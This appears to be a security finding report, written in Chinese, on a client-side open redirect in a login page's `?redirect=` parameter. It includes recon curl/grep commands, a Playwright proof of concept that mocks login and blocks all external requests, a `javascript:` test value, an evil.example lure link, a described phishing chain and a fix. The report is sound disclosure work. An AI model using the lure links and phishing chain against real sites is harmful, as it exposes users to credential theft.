# portal2 Login `?redirect=` 登录成功后整页外跳（开放重定向）

> 与同目标另一条 `token-bridge-postmessage-login-injection-session-fixation` 不重复：
> 那条是 postMessage 写首方登录态；本条是**登录流程的 redirect 参数未做域名校验**，只造成跳转/钓鱼前置。

## 1. 根因（源码判据）

前端 Login 组件（构建产物 chunk，本例 `chunk-f456f6ba.628a3644.js`）登录成功分支：

```js
// case 0x17（登录成功）
localStorage.removeItem('iframe-login')
/^https?:\/\//i.test(this.redirect)
  ? (location.href = this.redirect)                                  // ← 只看 scheme，不比对域名
  : this.$router.replace({ path: this.redirect || '/' }).catch(() => {})
```

`this.redirect` 来源于路由守卫/`watch $route`：

```js
this.redirect = to.query.redirect
```

判据：`?redirect=` 只要是 `http://` 或 `https://` 开头，就直接赋给 `location.href`，**没有 origin 白名单、没有同源判断、没有相对路径强制**。

## 2. 前置条件

1. 受害者持有目标站有效账号并完成一次登录（攻击者用它做诱饵链接：`/login?redirect=https://evil.example/...`，用户看到的是本站登录页）；
2. 前端配置 `Config.relatedHosts` / `asyncPointsLogin` 等允许进入该跳转分支 —— 实测真实前端配置下，登录接口返回 `code=0` 即可进入（本次用 page.route mock 驱动，未使用真实账号）；
3. 无需服务端改动、无需受害者点额外链接；SPA 壳 200（本例 962B）即可接收参数。

## 3. 零账号静态确认

```bash
# ① 确认参数被前端接收（顶层仍是 SPA 壳）
curl -skD- -o /dev/null 'https://TARGET/login?redirect=https%3A%2F%2Fexample.com%2Fprobe'

# ② 抓构建产物，定位跳转分支
curl -sk 'https://TARGET/' -o index.html
grep -oE 'chunk-[a-z0-9]+\.[a-z0-9]+\.js' index.html | sort -u
# 对每个 chunk：
for u in $(grep -oE '/[^"]*chunk-[a-z0-9]+\.[a-z0-9]+\.js' index.html | sort -u); do
  curl -sk "https://TARGET$u" -o c.js
  grep -nE 'https\?:\\/\\/|location\.href *=|query\.redirect|this\.redirect' c.js && echo "== HIT $u"
done
```

命中特征：同时出现 `location.href = this.redirect`（或等价 `location.href=this.redirect`）与 `\^https\?:\\/\\/` 的正则判断，且该 chunk 内 **grep 不到** 域名白名单/`endsWith('.target.com')`/`indexOf(location.host)` 之类的校验。

## 4. 动态复现（Playwright + mock 登录，零真实账号）

思路：拦截登录接口，返回成功；其余外域请求一律 abort。登录成功与否只影响是否进入 `case 0x17`。

```python
import json, os, re, sys, time, urllib.parse as up
from playwright.sync_api import sync_playwright

TARGET = "https://TARGET"
CANARY = "https://example.com/redir" + str(int(time.time()) % 10000)   # 换成自己的接收域名
spa_base = TARGET + "/login?redirect=" + up.quote(CANARY, safe="")

proxy_cfg = None
if os.environ.get("HTTPS_PROXY"):
    pu = up.urlparse(os.environ["HTTPS_PROXY"])
    proxy_cfg = {"server": f"http://{pu.hostname}:{pu.port}",
                 "username": pu.username, "password": pu.password}

navs, routed = [], []

with sync_playwright() as p:
    b = p.chromium.launch(executable_path="/usr/local/bin/chromium", headless=True,
        args=["--no-sandbox", "--disable-dev-shm-usage", "--ignore-certificate-errors"])
    ctx = b.new_context(ignore_https_errors=True, proxy=proxy_cfg)
    pg = ctx.new_page()

    def handler(route, req):
        url = req.url
        # 登录接口：mock 成功（字段按目标实际响应补全）
        if re.search(r"/crm/login$", url):
            routed.append(("MOCK-login", req.method, url))
            route.fulfill(status=200,
                headers={"content-type": "application/json",
                         "access-control-allow-origin": TARGET,
                         "access-control-allow-credentials": "true"},
                body=json.dumps({"code": 0, "msg": "ok", "data": {}}))
            return
        if url.startswith(TARGET):
            route.continue_()
            return
        # 任何外域请求：记录后阻断，确保零范围外出网
        routed.append(("ABORT-egress", req.method, url))
        route.abort()

    pg.route("**/*", handler)
    pg.on("framenavigated", lambda f: navs.append(f.url))

    pg.goto(spa_base, wait_until="domcontentloaded", timeout=45000)
    time.sleep(2)

    # 触发登录提交：选择器按目标实际 DOM 调整
    try:
        pg.fill("input[type=text], input[name=username], input[type=email]", "probe_user")
        pg.fill("input[type=password]", "Probe_Pass_123")
        pg.click("button[type=submit], .login-btn")
    except Exception as e:
        print("[warn] form interact:", str(e).split("\n")[0])

    time.sleep(6)
    try:
        print("eval ok, url =", pg.evaluate("location.href"))
    except Exception as e:
        print("eval_err =", str(e).split("\n")[0])   # 阳性信号：上下文被导航销毁
    print("navigations =", json.dumps(navs, ensure_ascii=False))
    print("routes =", json.dumps(routed, ensure_ascii=False))
    b.close()
```

### 阴性/边界对照（同一脚本跑三组 redirect）

| redirect 取值 | 预期 | 说明 |
| --- | --- | --- |
| `https%3A%2F%2Fexample.com%2Fredir<n>` | **外跳** | 命中 `^https?://` → `location.href` |
| `javascript:window.__canary<n>=1` | 留站、标记不写入 | 不匹配正则 → 走 `$router.replace` 当相对路径 |
| `%2F%2Fexample.com%2Fds<n>` | 留站 | `//` 开头不是 `^https?://`，被当路径 pushState |
| `%2Freview` | 留站 | 正常相对路径 |

## 5. 判据（怎么算成立）

- `routed` 里出现 `ABORT-egress ... https://example.com/redir<n>` → 浏览器确实对外域发起了顶层 GET；
- `pg.evaluate` 抛 `Execution context was destroyed, most likely because of a navigation` → 整页导航已发生（**这是阳性证据，不是脚本 bug**）；
- `navigations` 末尾出现外域 URL 或 `chrome-error://chromewebdata/`（被 abort 后），且此前停留在 `/login?...`；
- 对照组的 marker 未写入、URL 仍在目标源，排除「页面本来就会跳」。

## 6. 失败时的常见原因

| 现象 | 原因 / 处理 |
| --- | --- |
| 提交后什么都没发生 | mock 响应缺 `access-control-allow-origin`（跨源 `/crm/login`）或 `code != 0`，前端走失败分支；补 ACAO + credentials |
| 登录成功但留在本站 | redirect 用了 `//host`、`/path`、`\\host`、`https:/host` 等变形 —— 都不匹配 `^https?:\/\/`，只会被 `$router.replace` 当路径；必须完整的 `http(s)://` |
| 参数被截断 | 未对 redirect 值 URL 编码，`&`/`#` 被 query 解析吃掉；用 `urllib.parse.quote(v, safe='')` |
| `page.evaluate` 报执行上下文销毁 | 正常的阳性信号；改用 `framenavigated` 事件或 `context.route` 记录取证 |
| 外域请求真的发出去了 | route handler 未默认 abort 非目标请求；必须先 abort 再判定，避免把验证变成真实钓鱼流量 |
| 真实账号登录后不跳 | 目标前端配置（`Config.relatedHosts` / `asyncPointsLogin`）限制了跳转分支；用 mock `code=0` 即可复现客户端逻辑，报告中注明驱动方式 |
| 只在自己账号上看到跳转，无法证明危害 | 本条是 client-side open redirect，危害依赖「受害者完成登录」；不需要受害者凭据外泄即可成立 |

## 7. 影响与边界

- **影响**：`low`。钓鱼/凭据收集前置 —— 攻击者给受害者一个看起来完全属于本站的登录链接（域名正确、页面正确），登录成功后自动落到攻击者站点，可无缝套「会话异常，请重新登录」表单收集账号密码/二次验证码；也可用于把刚登录的用户引导到恶意下载/授权页。
- **不是** 同源脚本执行：`javascript:` 伪协议不会进 `location.href` 分支；`//host` 也不会。不要把它升级成 XS* 类结论。
- **不是** 服务端 302：整条链路在客户端，`curl` 直接请求只会拿到 200 SPA 壳，必须用浏览器验证。
- **修复建议**：解析 redirect 为 `URL` 后与固定 origin 白名单比对（拒绝 `//`、`\`、`@`、多级编码变形），或干脆只接受以 `/` 开头的同源相对路径并在拼接前 `encodeURIComponent`。

## 8. 参考（本次实测环境）

- 入口：`https://TARGET/login?redirect=https%3A%2F%2Fexample.com%2Fredir<n>`
- 登录接口：`POST https://<OPEN_API_HOST>/crm/login`（真实链路需有效账号；本次在 route 层 mock 为 `{"code":0}`）
- 前端 chunk：`chunk-f456f6ba.628a3644.js`（构建 hash 会变，按 §3 grep 重新定位）
- 产物：`/opt/artex/data/tasks/240/i8267/probe7_20261110-091627.json`（含 navigations / route 记录 / eval_err）
- 验证方式：Playwright + 本机 Chrome，经本地 mitm；外域请求全部本地 abort，零范围外出网
